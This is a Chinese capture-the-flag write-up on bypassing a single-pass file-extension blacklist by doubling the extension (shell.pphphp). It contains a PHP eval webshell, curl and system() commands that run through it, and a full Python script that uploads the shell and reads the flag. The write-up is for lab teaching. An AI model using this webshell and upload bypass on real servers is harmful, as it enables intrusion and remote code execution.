# 双写绕过

- **原理**：服务端用 `str_ireplace` 把黑名单后缀词替换成空，但只替换一遍、不回头复检；把被删的词在文件名里双写，删掉中间那份后，两侧残片重新拼回被禁后缀，从而落地可解析的木马文件。
- **条件**：黑名单词（`php`、`phtml`、`asp`、`jsp` 等）经单次字符串删除处理，而非循环反复过滤到无黑名单词为止。
- **适用场景**：上传服务端做了后缀黑名单删除，但删除只过一遍；需要构造双写后缀绕过黑名单上传 PHP 木马。

## 题目信息

- **分类**：Web → 文件上传 → 双写绕过
- **目标**：上传木马 → 拿 shell → 读 flag。
- **表单**：上传表单 `name=file`，提交按钮 `name=submit`。

## 源码分析（题目把关键代码写在注释里）

```php
$name = basename($_FILES['file']['name']);   // 取文件名
$blacklist = array("php","php5","php4","php3","phtml","pht",
                   "jsp","jspa","jspx","jsw","jsv","jspf","jtml",
                   "asp","aspx","asa","asax","ascx","ashx","asmx",
                   "cer","swf","htaccess","ini");
$name = str_ireplace($blacklist, "", $name); // 把黑名单词替换成空（只替换一次!）
```

关键点：`str_ireplace` 把黑名单里的词删掉，但只过一遍——这就是双写绕过的突破口。

## 漏洞原理：双写绕过

`str_ireplace` 从头扫一遍，遇到黑名单词就删掉，然后继续往后；**不会回头再检查删完后新拼出来的字符串**。

以上传文件名 `shell.pphphp` 为例：

```text
shell.pphphp
        ↑↑↑ 中间的 "php" 命中黑名单 → 被删掉
删除后剩下: shell.p + hp  =  shell.php   ← 又拼出一个 php!
```

因为替换只做一次，新拼出来的 `php` 不会再被检查，于是 `.php` 木马成功落地。

对比：如果是 `while` 循环反复替换直到没有黑名单词，双写就没用了；本题只替换一次，所以能绕。

## 解题步骤

### 1. 制作一句话木马

新建文件，内容：

```php
<?php @eval($_POST['ant']); ?>
```

### 2. 双写后缀上传

把文件名改成 `shell.pphphp`（关键），然后上传：

- 浏览器直接传：选择文件 → Submit；
- 或抓包改包：`filename="shell.pphphp"`。

上传成功后页面回显相对路径：

```text
upload/shell.php
```

注意：传的是 `pphphp`，服务器存成了 `shell.php`——双写生效了。

### 3. 确认路径 + 拿 shell

木马地址 = 域名 + `/upload/shell.php`：

```text
http://<靶机>:10800/upload/shell.php
```

**方式 A —— 蚁剑（推荐）**

| 项 | 值 |
| --- | --- |
| URL | `http://<靶机>:10800/upload/shell.php` |
| 连接密码 | `ant` |
| 编码器 | `default`（明文木马必须选这个） |

测试连接 → 添加 → 双击打开，即可看到服务器文件。

**方式 B —— 纯手工 POST**

```bash
curl -X POST "http://<靶机>:10800/upload/shell.php" -d "ant=echo 123;"
```

返回 `123` 就说明木马可用。

### 4. 找 flag 文件

flag 一般在网站目录 `/var/www/html/` 下，文件名是下划线 + 随机数字。用木马执行：

```php
ant=print_r(scandir('/var/www/html'));
```

实测列出：`.`, `..`, `flag_308614096.php`, `index.php`, `upload`。那个 `flag_xxxxx.php` 就是答案文件。数字每次都不一样，以自己列出来的为准。

### 5. 读 flag

坑：flag 文件是 `.php`，内容形如 `<?php // ctfhub{...}`。直接 `cat` 或打开页面，浏览器会把 `<?php` 当 HTML 标签吞掉，看到空白。

可靠办法——用 `grep` 把 flag 抠出来（纯文本输出，不会被吞）：

```php
ant=system("grep -o 'ctfhub{[^}]*}' /var/www/html/flag_308614096.php");
```

或用 PHP 直接读：

```php
ant=echo file_get_contents('/var/www/html/flag_308614096.php');
```

然后 Ctrl+U 看源码，在源码里找 `ctfhub{...}`。

## 完整 PoC（Python 一键复现）

```python
import urllib.request, urllib.parse, re

BASE = "http://<靶机>:10800"
SHELL = BASE + "/upload/shell.php"

# 1. 上传双写后缀木马（filename 必须是 pphphp）
boundary = "----wb"
body = (
    f"--{boundary}\r\n"
    f'Content-Disposition: form-data; name="file"; filename="shell.pphphp"\r\n'
    f"Content-Type: application/octet-stream\r\n\r\n"
    f'<?php @eval($_POST["ant"]); ?>\r\n'
    f"--{boundary}\r\n"
    f'Content-Disposition: form-data; name="submit"\r\n\r\n'
    f"Submit\r\n--{boundary}--\r\n"
).encode()
req = urllib.request.Request(BASE + "/", data=body,
     headers={"Content-Type": f"multipart/form-data; boundary={boundary}"})
print("上传返回:", urllib.request.urlopen(req, timeout=15).read().decode()[:120])

# 2. 列目录找 flag 文件
def ant(code):
    data = urllib.parse.urlencode({"ant": code}).encode()
    return urllib.request.urlopen(urllib.request.Request(SHELL, data=data),
                                  timeout=15).read().decode("utf-8", "replace")

r = ant('echo "L=".implode(",",scandir("/var/www/html"))."=END";')
fl = re.search(r'flag_\d+\.php', r).group(0)
print("flag 文件:", fl)

# 3. 读 flag
r2 = ant(f'system("grep -o \'ctfhub{{[^}}]*}}\' /var/www/html/{fl}");')
f = re.search(r'ctfhub\{[^}]*\}', r2)
print("FLAG:", f.group(0) if f else "看源码 Ctrl+U 找")
```

## 避坑总结

1. **后缀必须双写 `pphphp`**：直接传 `shell.php` 会被删成 `shell`（无后缀，不解析）。
2. **双写位置**：`pphphp` 中间那个 `php` 被删，两侧 `p+hp` 拼回 `php`；别写成 `phphp`（删完剩 `ph`，错了）。
3. **flag 文件名是下划线 `flag_数字.php`**，不是点号；数字每次随机，先列目录再读。
4. **flag 是 PHP 文件**，内容会被浏览器吞，用 `grep -o` 抠出纯 flag，或 Ctrl+U 看源码。
5. **蚁剑编码器选 `default`**：明文木马用 base64 编码器连不上。

- **Flag**：`________`
